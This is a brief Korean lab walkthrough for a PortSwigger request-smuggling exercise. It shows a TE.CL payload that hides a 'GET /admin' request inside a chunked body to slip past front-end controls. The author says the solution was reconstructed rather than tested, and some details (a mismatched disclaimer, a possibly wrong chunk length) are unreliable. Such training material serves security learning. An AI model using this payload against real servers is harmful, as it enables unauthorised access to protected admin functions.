# HTTP 요청 스머글링으로 프론트엔드 보안 통제 우회하기 (TE.CL)

- 원문: [Lab](https://portswigger.net/web-security/request-smuggling/exploiting/lab-bypass-front-end-controls-te-cl)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

TE.CL로 프론트엔드 보안 통제를 우회한다.

## 풀이

TE.CL 구조로 숨긴 /admin 요청을 청크 길이로 감싸 보낸다.

```
POST / HTTP/1.1
Content-Length: 4
Transfer-Encoding: chunked

87
GET /admin HTTP/1.1
Host: localhost
Content-Length: 10

x=
0

```

## 포인트

- 청크 길이(87 등)는 숨긴 요청 바이트 수에 맞춰 조정.
